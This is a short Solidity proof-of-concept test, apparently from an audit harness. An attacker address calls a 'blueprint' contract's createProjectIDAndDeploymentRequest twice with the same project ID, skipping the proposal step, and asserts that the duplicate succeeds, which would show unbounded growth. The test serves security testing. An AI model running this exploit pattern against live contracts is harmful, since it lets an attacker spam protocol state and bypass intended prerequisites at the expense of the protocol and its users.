// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_9019_L09_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        address attacker = address(0xA11CE);
        _attacker(attacker);
        _protocol(address(blueprint));

        bytes32 pid = keccak256("spamProject");
        string memory base64Proposal = "proposal";
        string memory serverURL = "http://example.com";

        vm.startPrank(attacker);
        // First call: skip proposal prerequisite, directly create project and deployment request
        bytes32 reqID = blueprint.createProjectIDAndDeploymentRequest(pid, base64Proposal, serverURL);
        require(reqID != bytes32(0), "first call failed");

        // Attempt to spam same projectId
        bool success;
        try blueprint.createProjectIDAndDeploymentRequest(pid, base64Proposal, serverURL) {
            success = true;
        } catch {
            success = false;
        }
        vm.stopPrank();

        // If vulnerability exists, second call should succeed and list should grow.
        assertTrue(success, "spam call failed - no unbounded growth");
    }
}
